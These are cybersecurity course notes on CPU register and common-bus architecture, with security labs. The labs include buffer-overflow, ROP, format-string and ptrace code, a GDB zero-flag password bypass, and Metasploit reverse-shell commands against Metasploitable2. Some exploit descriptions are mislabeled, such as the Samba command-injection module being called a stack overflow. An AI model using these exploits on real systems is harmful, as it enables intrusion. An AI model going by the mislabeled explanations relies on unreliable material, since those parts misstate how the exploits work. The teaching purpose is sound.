# Register Communication via Common Bus

### Comprehensive Notes — Cybersecurity Student Edition

> **Course:** Computer Architecture | **Department:** Cybersecurity
> **Source:** Gate Smashers Lecture Transcript — "How Registers Communicate via Common Bus"
> **Perspective:** Theory + Security Implications + Practical Lab Exercises

---

## Table of Contents

1. [Introduction — Why Registers Matter](#1-introduction--why-registers-matter)
2. [Types of Registers in a Computer](#2-types-of-registers-in-a-computer)
3. [The Common Bus Architecture](#3-the-common-bus-architecture)
4. [Multiplexers — The Traffic Controllers](#4-multiplexers--the-traffic-controllers)
5. [How Data Transfers Between Registers](#5-how-data-transfers-between-registers)
6. [Key Exam Formulas](#6-key-exam-formulas)
7. [Cybersecurity Perspective: Registers as Attack Targets](#7-cybersecurity-perspective-registers-as-attack-targets)
8. [Attack Techniques Tied to Register Architecture](#8-attack-techniques-tied-to-register-architecture)
9. [Practical Lab Exercises](#9-practical-lab-exercises)
10. [Metasploitable2 Lab Correlation](#10-metasploitable2-lab-correlation)
11. [Web Application Parallel](#11-web-application-parallel)
12. [Tools Reference](#12-tools-reference)
13. [Quick Reference Summary](#13-quick-reference-summary)

---

## 1. Introduction — Why Registers Matter

Registers are the **fastest, smallest, and most critical** storage units in a computer. They live directly inside the CPU and hold data that is being actively used — instructions being decoded, values being computed, memory addresses being referenced.

```
Memory Hierarchy (Speed & Size):
                                ┌──────────┐
                                │Registers │  ← Fastest (< 1 ns), Smallest (bytes)
                                └────┬─────┘
                           ┌─────────▼──────────┐
                           │   CPU Cache (L1/L2) │  (nanoseconds, KB-MB)
                           └─────────┬───────────┘
                      ┌──────────────▼───────────────┐
                      │        RAM (Main Memory)      │  (nanoseconds, GB)
                      └──────────────┬───────────────┘
              ┌───────────────────────▼──────────────────────┐
              │           Secondary Storage (SSD/HDD)        │  (ms, TB)
              └──────────────────────────────────────────────┘
```

> **Security Insight:** Because registers hold the most sensitive live data (passwords in transit, encryption keys, memory addresses), they are prime targets for hardware-level attacks like cold boot, Spectre, and debugging-based extraction.

---

## 2. Types of Registers in a Computer

| Register                          | Purpose                                           | Security Relevance                                           |
| --------------------------------- | ------------------------------------------------- | ------------------------------------------------------------ |
| **Program Counter (PC)**          | Holds address of NEXT instruction to execute      | Controlling PC = controlling execution flow (EIP/RIP in x86) |
| **Instruction Register (IR)**     | Holds the CURRENT instruction being decoded       | Malicious instructions land here                             |
| **Accumulator (ACC)**             | Holds intermediate ALU results                    | Arithmetic overflow attacks target this                      |
| **Data Register (DR)**            | Transfers data to/from memory                     | Data in transit — leakable via side channels                 |
| **Memory Address Register (MAR)** | Holds the memory address for read/write           | Buffer overflows corrupt values that end up here             |
| **Memory Buffer Register (MBR)**  | Holds data fetched from / to be written to memory | Heartbleed-style over-reads expose MBR contents              |
| **Temporary Registers**           | Intermediate scratch-pad for operations           | Used heavily in compiler-generated exploit code (ROP)        |
| **Input / Output Registers**      | Interface between CPU and I/O devices             | Device driver vulnerabilities expose these                   |
| **Stack Pointer (SP)**            | Points to top of the stack                        | Stack overflow attacks corrupt this                          |
| **Base Pointer (BP)**             | Points to base of current stack frame             | Stack frame pivoting in exploits                             |
| **General Purpose Registers**     | Flexible use — data, addresses, counters          | Shellcode places values here before syscalls                 |

### x86/x86_64 Register Map (Critical for Exploitation)

```
32-bit (x86)       64-bit (x86_64)     Purpose
─────────────────────────────────────────────────────────────────
EAX               RAX               Accumulator / return value
EBX               RBX               Base register
ECX               RCX               Counter
EDX               RDX               Data register
ESI               RSI               Source index (string ops)
EDI               RDI               Destination index (string ops)
ESP               RSP               Stack Pointer ← critical for exploits
EBP               RBP               Base Pointer  ← critical for exploits
EIP               RIP               Instruction Pointer ← THE exploit target
                  R8–R15            Additional 64-bit registers
EFLAGS            RFLAGS            Status/condition flags (ZF, CF, SF, OF)
```

> **The hacker's golden rule:** Control **EIP/RIP** → control the program.
> Every buffer overflow, ROP chain, and heap exploit ultimately aims to control what value ends up in EIP/RIP — the Program Counter register.

---

## 3. The Common Bus Architecture

### The Problem Without a Common Bus

If every register needed a **direct wire** to every other register, the number of connections would be:

```
Connections = N × (N - 1)    where N = number of registers

4 registers:  4 × 3 = 12 connections
8 registers:  8 × 7 = 56 connections
16 registers: 16 × 15 = 240 connections ← completely impractical
```

### The Solution: One Shared Bus

Instead of point-to-point wires, all registers share ONE common bus:

```
┌─────────┐    ┌─────────┐    ┌─────────┐    ┌─────────┐
│   Reg A │    │   Reg B │    │   Reg C │    │   Reg D │
│ A3A2A1A0│    │ B3B2B1B0│    │ C3C2C1C0│    │ D3D2D1D0│
└────┬────┘    └────┬────┘    └────┬────┘    └────┬────┘
     │              │              │              │
     └──────────────┴──────────────┴──────────────┘
                          │
                   COMMON BUS
                   (4 wires for 4-bit registers)
                          │
     ┌──────────────┬─────┴──────┬──────────────┐
     ▼              ▼            ▼              ▼
   ALU           Memory        I/O          Other
                                           Devices
```

**Advantages:**

- Drastically fewer wires
- Simpler hardware design
- Easier to add new components (just connect to the bus)

**Disadvantage (Security Relevant):**

- Only ONE transfer can happen at a time
- The bus is SHARED — a compromised component can monitor everything on it

---

## 4. Multiplexers — The Traffic Controllers

### What is a Multiplexer (MUX)?

A multiplexer selects ONE of N inputs and routes it to a single output. It's the **selector switch** of the bus.

```
4:1 Multiplexer

  Input 0 (A) ─────┐
  Input 1 (B) ─────┤
  Input 2 (C) ─────┤  MUX  ──────► Output
  Input 3 (D) ─────┘
                    ▲
              S1   S0    (Select Lines)
```

### Truth Table — 4:1 MUX

| S1  | S0  | Selected Input | Register Data on Bus |
| --- | --- | -------------- | -------------------- |
| 0   | 0   | Input 0        | Register A data      |
| 0   | 1   | Input 1        | Register B data      |
| 1   | 0   | Input 2        | Register C data      |
| 1   | 1   | Input 3        | Register D data      |

### How MUXes Connect to Registers (4-bit example)

Each BIT POSITION across all registers gets its own multiplexer:

```
Bit Position 0:         Bit Position 1:
  A0 ─┐                  A1 ─┐
  B0 ─┤ MUX0 → Bus[0]    B1 ─┤ MUX1 → Bus[1]
  C0 ─┤                  C1 ─┤
  D0 ─┘                  D1 ─┘
       ▲                       ▲
      S1,S0                   S1,S0 (same select lines!)

Bit Position 2:         Bit Position 3:
  A2 ─┐                  A3 ─┐
  B2 ─┤ MUX2 → Bus[2]    B3 ─┤ MUX3 → Bus[3]
  C2 ─┤                  C3 ─┤
  D2 ─┘                  D3 ─┘
       ▲                       ▲
      S1,S0                   S1,S0
```

**All MUXes share the same select lines S1, S0** — so selecting register A selects ALL bits of A simultaneously.

### Full Architecture Diagram

```
         Registers (4-bit each)
   ┌────────┬────────┬────────┬────────┐
   │  A     │   B    │   C    │   D    │
   │A3A2A1A0│B3B2B1B0│C3C2C1C0│D3D2D1D0│
   └┬─┬─┬─┬┘└┬─┬─┬─┬┘└┬─┬─┬─┬┘└┬─┬─┬─┬┘
    │ │ │ │  │ │ │ │  │ │ │ │  │ │ │ │
    ▼ │ │ │  ▼ │ │ │  ▼ │ │ │  ▼ │ │ │
  MUX0  │ │ MUX1  │ MUX2  │ MUX3
    │   │ │   │   │   │   │   │
    ▼   ▼ ▼   ▼   ▼   ▼   ▼   ▼
  Bus[0] Bus[1] Bus[2] Bus[3]
         ──────────────────────
               COMMON BUS
         ──────────────────────
                 │
    ┌────────────┼────────────┐
    │     (Load signals)      │
    ▼            ▼            ▼
  Load A      Load B      Load C / D
  (from      (ACTIVE if   (inactive)
  control    instruction
   unit)     says "→ B")
```

---

## 5. How Data Transfers Between Registers

### Example: Transfer Register A → Register B

This is a two-step process controlled by the **Control Unit**:

```
Instruction: Move contents of A into B
```

**Step 1: Load A onto the bus**

```
Control Unit sets: S1=0, S0=0  (select Register A)

MUX behavior:
  MUX0 selects A0 → Bus[0] = A0
  MUX1 selects A1 → Bus[1] = A1
  MUX2 selects A2 → Bus[2] = A2
  MUX3 selects A3 → Bus[3] = A3

Bus now carries: [A3, A2, A1, A0]  ← A's complete value
```

**Step 2: Write bus value into B**

```
Control Unit sends: Load_B = 1 (ACTIVE)
                    Load_A = 0
                    Load_C = 0
                    Load_D = 0

Register B reads from bus on next clock edge:
  B0 ← Bus[0] = A0
  B1 ← Bus[1] = A1
  B2 ← Bus[2] = A2
  B3 ← Bus[3] = A3

Result: B now contains the value that was in A
```

**Timing Diagram:**

```
Clock:    ▁▁▁███▁▁▁███▁▁▁███
                │       │
Step 1:         │       │
  S1,S0 = 00   │       │
  Bus ← A's    │       │
  value        │       │
                        │
Step 2:                 │
  Load_B = 1           │
  B ← Bus value        │
```

### All Possible Transfers (4 registers, S1/S0 combinations)

| S1  | S0  | Source on Bus | Activate Load for Destination    |
| --- | --- | ------------- | -------------------------------- |
| 0   | 0   | Register A    | Load_B=1 or Load_C=1 or Load_D=1 |
| 0   | 1   | Register B    | Load_A=1 or Load_C=1 or Load_D=1 |
| 1   | 0   | Register C    | Load_A=1 or Load_B=1 or Load_D=1 |
| 1   | 1   | Register D    | Load_A=1 or Load_B=1 or Load_C=1 |

> Note: You can also write A→A (load A on bus, activate Load_A), though it's redundant. All registers see the bus data, but only the one with an active LOAD signal actually latches it.

---

## 6. Key Exam Formulas

These are the two most commonly tested formulas from this topic:

### Formula 1: Number of Multiplexers Required

```
Number of MUXes = Number of bits in each register (word size)

Examples:
  4-bit registers  → 4 MUXes  (4:1 each)
  8-bit registers  → 8 MUXes  (8:1 each — if 8 registers)
  16-bit registers → 16 MUXes
  32-bit registers → 32 MUXes
  64-bit registers → 64 MUXes
```

**Intuition:** Each MUX handles one bit position across all registers. You need as many MUXes as there are bit lanes on the bus.

### Formula 2: Size (Input Count) of Each Multiplexer

```
MUX size = K : 1    where K = Number of registers

Examples:
  4 registers  → 4:1 MUX  → needs 2 select lines (2² = 4)
  8 registers  → 8:1 MUX  → needs 3 select lines (2³ = 8)
  16 registers → 16:1 MUX → needs 4 select lines (2⁴ = 16)
  N registers  → N:1 MUX  → needs log₂(N) select lines
```

**Number of Select Lines:**

```
Select lines = log₂(Number of registers)
```

### Complete Formula Table

| Registers | Bits per Register | MUX Count | MUX Size | Select Lines |
| --------- | ----------------- | --------- | -------- | ------------ |
| 4         | 4                 | 4         | 4:1      | 2            |
| 4         | 8                 | 8         | 4:1      | 2            |
| 4         | 16                | 16        | 4:1      | 2            |
| 8         | 16                | 16        | 8:1      | 3            |
| 16        | 32                | 32        | 16:1     | 4            |

---

## 7. Cybersecurity Perspective: Registers as Attack Targets

> 🔐 **Core Insight:** Registers are where all sensitive computation happens — keys are derived, passwords are compared, addresses are calculated. An attacker who reads or controls registers reads or controls everything.

### Register Security Map

```
┌─────────────────────────────────────────────────────────────────┐
│                    REGISTER ATTACK SURFACE                      │
│                                                                 │
│  EIP/RIP ◄──────── #1 target: buffer overflow, ROP chains      │
│  ESP/RSP ◄──────── #2 target: stack pivoting, stack spraying   │
│  EBP/RBP ◄──────── #3 target: frame pointer overwrite          │
│  EAX/RAX ◄──────── return values (syscall numbers, passwords)   │
│  ECX/RCX ◄──────── loop counters, string lengths               │
│  EDI/RDI, ESI/RSI ◄ string operations, first syscall args      │
│                                                                 │
│  EFLAGS/RFLAGS ◄── zero flag (ZF) used in comparisons:        │
│                     if (password == correct) → ZF=1 → branch   │
│                     Timing of ZF change = timing side channel   │
└─────────────────────────────────────────────────────────────────┘
```

### The Common Bus as a Security Vulnerability

**Bus Contention / Shared Medium Attack:** The shared bus means all components share the same communication channel. In hardware:

- A compromised DMA device can **monitor** everything on the bus
- **Bus snooping** is a real hardware attack technique
- In software: any process that can read registers (via ptrace, /proc, debugging) sees live computation data

### Load Signal = Access Control

The **LOAD signal** from the lecture is hardware-level access control:

- Only the register with LOAD=1 accepts data
- This is analogous to **file permissions** at the hardware level
- If an attacker can manipulate LOAD signals (via a malicious driver or rootkit), they can redirect data to wrong registers

---

## 8. Attack Techniques Tied to Register Architecture

### 8.1 Stack Buffer Overflow — Hijacking EIP/RIP (The Program Counter Register)

The most direct register attack. The saved return address on the stack IS the value that gets loaded into EIP when a function returns.

```
Normal stack frame:
┌─────────────────────┐  ← High addresses
│   main()'s frame    │
│   ...               │
│   saved EIP ────────┼──────► main() continues here after vulnerable() returns
│   saved EBP         │
│   local buffer[64]  │  ← Low addresses
└─────────────────────┘

After overflow:
┌─────────────────────┐
│   main()'s frame    │
│   AAAAAAAAAAAAAAAA  │
│   BBBB (fake EBP)   │  ← EBP overwritten
│   CCCC (fake EIP) ──┼──────► Attacker's code / shellcode / ROP gadget
│   AAAAAAAAAAAAAAAA  │  ← buffer overflowed into here
└─────────────────────┘

When vulnerable() executes RET:
  POP EIP ← CCCC   (from stack)
  JMP to CCCC      (EIP now holds attacker's address)
```

**Bus architecture parallel:** The buffer overflow changes what value gets loaded into the Program Counter register — exactly like the MUX selecting wrong data and the LOAD signal firing.

---

### 8.2 Return-Oriented Programming (ROP) — Chaining Register Operations

When direct shellcode is blocked (NX/DEP), attackers chain existing code fragments ("gadgets") that manipulate registers.

```
Goal: Call execve("/bin/sh", NULL, NULL) — requires:
  RAX = 59 (syscall number for execve)
  RDI = address of "/bin/sh" string
  RSI = 0
  RDX = 0

ROP chain (each gadget ends in RET, which pops next address from stack):

Stack:          Action:
┌───────────┐
│ gadget1   │ → pop rdi; ret   (loads "/bin/sh" address into RDI)
│ "/bin/sh" │   ← value popped into RDI
│ gadget2   │ → pop rsi; ret   (loads 0 into RSI)
│ 0x0       │   ← value popped into RSI
│ gadget3   │ → pop rax; ret   (loads 59 into RAX)
│ 59        │   ← value popped into RAX
│ gadget4   │ → syscall        (executes execve)
└───────────┘

Architecture parallel:
  Each RET pops a new address into RIP — like the MUX selecting a new
  register on each clock cycle.
  Each gadget's effect = like one bus transfer (load specific register).
  ROP chain = a sequence of controlled register loads via the bus!
```

---

### 8.3 Register Smashing via Format Strings

Format string vulnerabilities can directly read register values from the stack.

```c
// Vulnerable code
printf(user_input);   // user controls format string

// On 64-bit Linux, printf reads arguments from registers:
//   1st arg: RDI (already used for format string)
//   2nd arg: RSI
//   3rd arg: RDX
//   4th arg: RCX
//   5th arg: R8
//   6th arg: R9
//   7th+: from stack

// Attacker sends: %lx %lx %lx %lx %lx %lx
// Reads: RSI, RDX, RCX, R8, R9, then stack values
// These may contain: pointers, canary values, heap addresses, keys!
```

---

### 8.4 Spectre — Poisoning the Multiplexer's "Select Lines" (Branch Predictor)

Spectre attacks the CPU's branch predictor — which is conceptually similar to the select lines of our MUX. The branch predictor "selects" which code path to speculatively execute.

```
Normal execution:
  if (x < array_size) {     ← branch predictor "selects" which path
      value = array[x];      ← speculative load (data hits cache)
  }

Spectre attack:
  1. Train branch predictor to "expect" the if() to be TRUE
  2. Send malicious x value (pointing to secret kernel memory)
  3. CPU speculatively executes: value = array[SECRET_BYTE]
     (SECRET_BYTE gets loaded into a register and cached)
  4. Permission check fails → CPU rolls back register state
  5. BUT cache state remains!
  6. Attacker measures timing to infer SECRET_BYTE value

Architecture parallel:
  The branch predictor = the select lines of a MUX
  Poisoning the predictor = setting wrong select lines
  Speculative register load = wrong data on bus
  Cache side channel = observing bus traffic indirectly
```

---

### 8.5 Hardware Debugging — Reading Register State Directly

Modern CPUs have debugging interfaces (JTAG, hardware breakpoints) that allow direct register reading.

```
Physical attack scenario:
  1. Attacker gets physical access to target board
  2. Connects JTAG debugger to debug port
  3. Halts CPU execution
  4. Reads ALL registers directly:
     - EIP: what instruction was executing
     - ESP/EBP: stack pointers (find stack in memory)
     - General registers: may contain encryption keys, passwords
  5. Dumps memory using MAR/MBR register manipulation

Tools used:
  - OpenOCD (open-source JTAG debugger)
  - Lauterbach TRACE32 (commercial)
  - J-Link (Segger)
```

---

### 8.6 ptrace — Software Register Access (Linux)

On Linux, the `ptrace` system call allows one process to read/write the registers of another (it's how GDB works, and also how some malware hides).

```c
// Reading all registers of a process
#include <sys/ptrace.h>
#include <sys/user.h>

struct user_regs_struct regs;
ptrace(PTRACE_ATTACH, target_pid, NULL, NULL);
ptrace(PTRACE_GETREGS, target_pid, NULL, &regs);

printf("EIP = %lx\n", regs.eip);     // Instruction pointer
printf("ESP = %lx\n", regs.esp);     // Stack pointer
printf("EAX = %lx\n", regs.eax);     // Might hold password hash!
printf("EBX = %lx\n", regs.ebx);
```

**Security implication:** If a malicious process can ptrace yours, it can read all your registers — including cryptographic keys mid-computation.

---

## 9. Practical Lab Exercises

> ⚠️ Run all labs on your own machines, VMs, or intentionally vulnerable environments only.

### Lab 1: Observing Register Values in GDB

**Goal:** See live register states — the actual values on the CPU's "bus" during execution.

```bash
cat > register_demo.c << 'EOF'
#include <stdio.h>

int add(int a, int b) {
    int result = a + b;
    return result;
}

int main() {
    int x = 10;
    int y = 20;
    int z = add(x, y);
    printf("Result: %d\n", z);
    return 0;
}
EOF

gcc -g -o register_demo register_demo.c

gdb ./register_demo

# In GDB:
(gdb) break add             # Stop at add() function
(gdb) run

# When stopped:
(gdb) info registers        # Show ALL registers
(gdb) info registers eax ebx ecx edx   # Specific registers
(gdb) print $eax            # Print one register
(gdb) display $eip          # Auto-display EIP on every step

# Step through and watch registers change:
(gdb) stepi                 # Execute ONE instruction
(gdb) info registers        # See what changed
(gdb) stepi
(gdb) info registers

# See what's at the address in EIP:
(gdb) x/5i $eip             # Show 5 instructions at EIP

# See the stack (what ESP points to):
(gdb) x/20x $esp            # 20 hex words from stack pointer
```

---

### Lab 2: Buffer Overflow — Controlling EIP (The Program Counter Register)

**Goal:** Overwrite the saved EIP on the stack, controlling what gets loaded into the program counter.

```bash
cat > overflow.c << 'EOF'
#include <stdio.h>
#include <string.h>

void win() {
    printf("[+] You controlled the Program Counter register!\n");
    printf("[+] EIP was redirected to win() at %p\n", win);
}

void vulnerable(char *input) {
    char buffer[32];
    printf("[*] buffer is at: %p\n", buffer);
    printf("[*] win() is at:  %p\n", win);
    strcpy(buffer, input);   // No bounds check — overflow here
    printf("[*] Input received: %s\n", buffer);
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        printf("Usage: %s <input>\n", argv[0]);
        return 1;
    }
    vulnerable(argv[1]);
    return 0;
}
EOF

# Compile without protections
gcc -o overflow overflow.c -fno-stack-protector -no-pie -z execstack -m32

# Check security features
checksec --file=overflow

# Step 1: Find the offset to EIP
# Try increasing lengths until it crashes:
./overflow $(python3 -c "print('A'*32)")    # Normal
./overflow $(python3 -c "print('A'*40)")    # Maybe crash
./overflow $(python3 -c "print('A'*44)")    # Find exact

# Step 2: Use GDB to find exact offset
gdb ./overflow
(gdb) run $(python3 -c "print('A'*32 + 'B'*4 + 'C'*4 + 'D'*4)")
(gdb) info registers eip
# If EIP = 0x43434343, offset = 36 (32 A's + 4 B's)

# Step 3: Find win()'s address (it prints it when you run the program)
./overflow test
# Note the address of win()

# Step 4: Overwrite EIP with win()'s address
# If win() is at 0x08049196, in little-endian: \x96\x91\x04\x08
./overflow $(python3 -c "
import struct
padding = b'A' * 36                    # fills buffer + saved EBP
win_addr = struct.pack('<I', 0x08049196)  # win() address, little-endian
print((padding + win_addr).decode('latin-1'))
")

# What just happened:
# You changed what gets LOADED INTO EIP (the program counter register)
# This is the software equivalent of controlling the MUX select lines
# to put your desired "instruction address" onto the bus!
```

---

### Lab 3: ROP Chain — Controlled Register Loading

**Goal:** Use ROP gadgets to load specific values into registers (like the MUX architecture loading register values onto the bus).

```bash
# Install pwntools and ROPgadget
pip install pwntools
pip install ROPgadget

# Find ROP gadgets in a binary
ROPgadget --binary /bin/ls | grep "pop rdi"
ROPgadget --binary /bin/ls | grep "pop rax"
ROPgadget --binary /bin/ls | grep "syscall"

# Using pwntools to build a ROP chain:
cat > rop_demo.py << 'EOF'
from pwn import *

# Load the binary
elf = ELF('./overflow')

# Find gadgets
rop = ROP(elf)

# Show available gadgets
print(rop.dump())

# Each gadget is like one MUX select + LOAD operation:
# "pop rdi ; ret" → select bus value, load it into RDI
EOF

python3 rop_demo.py
```

---

### Lab 4: Reading Register State with ptrace

**Goal:** Write a tool that reads another process's registers — simulating hardware bus monitoring.

```bash
cat > read_regs.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <sys/ptrace.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <sys/user.h>
#include <unistd.h>

int main(int argc, char *argv[]) {
    if (argc != 2) {
        printf("Usage: %s <pid>\n", argv[0]);
        return 1;
    }

    pid_t target = atoi(argv[1]);
    struct user_regs_struct regs;

    // Attach to the process
    if (ptrace(PTRACE_ATTACH, target, NULL, NULL) == -1) {
        perror("ptrace attach failed (need sudo or same user)");
        return 1;
    }

    wait(NULL);  // Wait for the process to stop

    // Read all registers
    ptrace(PTRACE_GETREGS, target, NULL, &regs);

    printf("=== Register State of PID %d ===\n", target);
    printf("RIP (Program Counter): 0x%llx\n", regs.rip);
    printf("RSP (Stack Pointer):   0x%llx\n", regs.rsp);
    printf("RBP (Base Pointer):    0x%llx\n", regs.rbp);
    printf("RAX:                   0x%llx\n", regs.rax);
    printf("RBX:                   0x%llx\n", regs.rbx);
    printf("RCX:                   0x%llx\n", regs.rcx);
    printf("RDX:                   0x%llx\n", regs.rdx);
    printf("RSI:                   0x%llx\n", regs.rsi);
    printf("RDI:                   0x%llx\n", regs.rdi);

    // Detach
    ptrace(PTRACE_DETACH, target, NULL, NULL);
    return 0;
}
EOF

gcc -o read_regs read_regs.c

# Run a long-running process in background
sleep 1000 &
TARGET_PID=$!
echo "Target PID: $TARGET_PID"

# Read its registers
./read_regs $TARGET_PID

# What you're seeing:
# These are the actual values on the CPU's "data bus" for that process
# In a real attack, RAX might hold a decryption key at the right moment
```

---

### Lab 5: Observing the EFLAGS Register (Control Logic)

**Goal:** See how comparison operations affect the flags register — the basis of conditional jumps.

```bash
cat > flags_demo.c << 'EOF'
#include <stdio.h>
#include <string.h>

int check_password(char *input) {
    char correct[] = "Secret123";
    return strcmp(input, correct) == 0;  // Sets ZF=1 if equal
}

int main() {
    char input[50];
    printf("Enter password: ");
    scanf("%49s", input);

    if (check_password(input)) {
        printf("Access granted!\n");
    } else {
        printf("Access denied.\n");
    }
    return 0;
}
EOF

gcc -g -o flags_demo flags_demo.c

gdb ./flags_demo
(gdb) break check_password
(gdb) run
# Enter wrong password when prompted

(gdb) stepi                   # Step through instructions
(gdb) info registers eflags   # Watch the flags register

# Look for ZF (Zero Flag) — bit 6 of EFLAGS:
# After CMP instruction:
#   ZF=1 means the values were EQUAL (password correct)
#   ZF=0 means they were NOT EQUAL (password wrong)

# In a patch/bypass attack, you would:
# (gdb) set $eflags |= 0x40    # Force ZF=1 (bit 6)
# This tricks the program into thinking the password matched!
# This is like forcing a LOAD signal HIGH in the register architecture
```

---

### Lab 6: Format String — Leaking Register/Stack Values

```bash
cat > fmt_vuln.c << 'EOF'
#include <stdio.h>

int secret_key = 0xDEADBEEF;

void vulnerable() {
    char buf[100];
    printf("Secret key address: %p\n", &secret_key);
    printf("Enter format string: ");
    fgets(buf, 100, stdin);
    buf[strcspn(buf, "\n")] = 0;
    printf(buf);   // VULNERABLE
    printf("\n");
}

int main() {
    vulnerable();
    return 0;
}
EOF

gcc -o fmt_vuln fmt_vuln.c -no-pie

# Run it
./fmt_vuln
# Enter: %p %p %p %p %p %p %p %p %p %p %p %p
# You'll see stack values printed — these are register values saved on stack

# In 64-bit, first 6 format args come from registers:
# %1$lx = RSI, %2$lx = RDX, %3$lx = RCX, %4$lx = R8, %5$lx = R9
# %6$lx and beyond = stack

# Find your input buffer on the stack (look for 0x2570257025702570 = "%p%p%p%p")
echo "%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p" | ./fmt_vuln
```

---

## 10. Metasploitable2 Lab Correlation

### Register Architecture → Network Exploitation

When you exploit a network service, the same register operations happen on the **remote system** — you're remotely controlling EIP.

#### 10.1 vsftpd — Remote EIP Control

```bash
# Start Metasploit
msfconsole

use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS <metasploitable2_ip>
run

# After getting shell — observe register values:
# (via /proc or GDB if gdb is available on target)
shell
cat /proc/self/maps          # See memory layout
```

#### 10.2 Samba — Stack Buffer Overflow (Remote)

```bash
use exploit/multi/samba/usermap_script
set RHOSTS <metasploitable2_ip>
set PAYLOAD cmd/unix/reverse
set LHOST <your_kali_ip>
run

# What's happening at the register level:
# 1. Malicious data sent over network → arrives in recv() buffer
# 2. Buffer overflow corrupts saved EIP on remote system's stack
# 3. When function returns, EIP loads attacker's value
# 4. Remote CPU's Program Counter now points to shellcode
# 5. Shell spawns on remote machine
```

#### 10.3 Manual Buffer Overflow on Metasploitable2

```bash
# SSH into Metasploitable2 and run vulnerable programs directly:
ssh msfadmin@<metasploitable2_ip>
# password: msfadmin

# Look for SUID binaries (run with elevated privileges — dangerous if vulnerable)
find / -perm -4000 -type f 2>/dev/null

# Test each with long input:
strings /path/to/suid_binary   # See what the binary does

# From Kali, use GDB on a copy to develop the exploit:
scp msfadmin@<ip>:/vulnerable/binary ./
gdb ./binary
```

---

## 11. Web Application Parallel

Register communication maps to web application session and state management:

### Register Load/Select → Session Token Handling

```
Hardware:                          Web App:
─────────────────────────────────────────────────────
MUX select lines (S0, S1)         Session token / cookie
                                  "Which user's data to load?"

Register LOAD signal               Authorization check
                                  "Is this user allowed to load this data?"

Bus (shared medium)               HTTP connection / network
                                  "How data travels between components"

Register value                    Session state, user data
                                  "The actual data being transferred"
```

### Insecure Direct Object Reference (IDOR) — Wrong MUX Selection

```
Normal:
  User #5 sends request with session token
  Server sets "register selector" = 5 → loads User 5's data

IDOR Attack:
  Attacker changes parameter: ?user_id=1
  Server blindly sets "register selector" = 1 → loads Admin's data

// Test on your website:
GET /api/profile?user_id=1     ← If you're logged in as user 5
GET /api/orders?account=1
GET /download?file_id=1

// Fix (the LOAD signal check):
if ($requested_user_id !== $session_user_id && !$user->isAdmin()) {
    return 403;   // Load signal = 0, don't load
}
```

### Session Fixation — Pre-setting the Select Lines

```
Attack:
  Attacker knows victim's session ID (or forces victim to use a known one)
  After victim logs in, attacker uses that session ID
  Server "loads" the victim's register (session) for the attacker

// Test on your site:
// 1. Get a session token before login
// 2. Log in (token should CHANGE after auth)
// 3. If token doesn't change → session fixation vulnerability
```

### Mass Assignment — Activating Wrong LOAD Signals

```php
// Vulnerable (loads ALL bus data into ALL registers)
$user->update($request->all());

// Attack: Send extra fields the user shouldn't set
POST /update_profile
  name=Attacker
  email=attacker@evil.com
  role=admin              ← This shouldn't be user-settable!
  is_verified=true

// Fix (only activate LOAD for permitted fields)
$user->update($request->only(['name', 'email']));
```

---

## 12. Tools Reference

### For Register-Level Analysis

| Tool      | Command                    | What it Does                              |
| --------- | -------------------------- | ----------------------------------------- |
| GDB       | `gdb ./binary`             | Full register inspection and control      |
| pwndbg    | `gdb` (with pwndbg plugin) | Enhanced GDB for exploitation             |
| PEDA      | `gdb` (with PEDA plugin)   | Pattern generation, register tracking     |
| radare2   | `r2 ./binary`              | Disassembly + register analysis           |
| Ghidra    | GUI tool                   | Decompile binaries, trace register use    |
| objdump   | `objdump -d ./binary`      | Disassemble, see register operations      |
| strace    | `strace ./binary`          | Trace syscalls (register args visible)    |
| ltrace    | `ltrace ./binary`          | Trace library calls                       |
| checksec  | `checksec --file=./binary` | Check ASLR, NX, PIE, canary, RELRO        |
| ROPgadget | `ROPgadget --binary ./elf` | Find register-manipulating gadgets        |
| pwntools  | Python library             | Build exploits, automate register control |

### Key GDB Commands Cheat Sheet

```bash
# Start
gdb ./binary
gdb -p <pid>                     # Attach to running process
gdb --args ./binary arg1 arg2    # Pass arguments

# Breakpoints
break main                       # Break at function
break *0x08049196                # Break at address
info breakpoints                 # List breakpoints
delete 1                         # Delete breakpoint 1

# Run and Step
run                              # Run program
run arg1 arg2                    # Run with args
continue                         # Continue after breakpoint
stepi                            # Step one instruction (into calls)
nexti                            # Step one instruction (over calls)
finish                           # Run until function returns

# Registers
info registers                   # Show all registers
info registers eip eax esp       # Show specific registers
print $eax                       # Print register value
set $eip = 0x08049196            # SET a register value!
set $eflags |= 0x40              # Force zero flag = 1

# Memory
x/20x $esp                       # 20 hex words at ESP
x/20i $eip                       # 20 instructions at EIP
x/s 0x08049196                   # String at address
x/20c $eax                       # Characters at EAX

# Stack
backtrace                        # Show call stack
frame 0                          # Select stack frame
info frame                       # Show frame info

# Search
find $esp, +0x1000, 0x41414141   # Find value in range
```

---

## 13. Quick Reference Summary

### Register Communication Architecture

```
KEY CONCEPTS:

1. REGISTERS = Fastest storage, live inside CPU
   ├── Critical: PC(EIP/RIP), SP(ESP/RSP), BP(EBP/RBP)
   └── General: EAX, EBX, ECX, EDX, ESI, EDI

2. COMMON BUS = Shared wire connecting all registers
   ├── Only ONE transfer at a time
   ├── All connected components SEE the bus data
   └── Only the one with LOAD=1 actually STORES it

3. MULTIPLEXER = Selects which register feeds the bus
   ├── Number of MUXes = Register bit width
   └── MUX size (K:1) = Number of registers

4. LOAD SIGNAL = Hardware access control
   ├── LOAD=1 → register accepts data from bus
   └── LOAD=0 → register ignores bus (read-only mode)

5. SELECT LINES = Determine which register is "broadcasting"
   └── S lines needed = log₂(number of registers)
```

### Architecture → Security Mapping

```
Register PC (EIP/RIP)       ←→  Execution flow control (buffer overflow target)
Register SP (ESP/RSP)       ←→  Stack pivot, stack overflow
MUX select lines            ←→  Branch predictor (Spectre attack target)
LOAD signal                 ←→  Write permissions, authorization checks
Common bus (shared medium)  ←→  Shared memory, race conditions
Bus sniffing                ←→  Memory dumps, cold boot attacks
Register dump (ptrace)      ←→  Credential extraction from live processes
Controlling all registers   ←→  Full ROP chain exploitation
```

### Exam Formula Quick Reference

```
Number of MUXes needed   = Number of bits per register
MUX size (K:1)           = Number of registers
Select lines needed       = log₂(Number of registers)
Memory capacity           = 2^(address bus width)    [from previous lecture]
```

---

## Further Study Path

### Next Architecture Topics

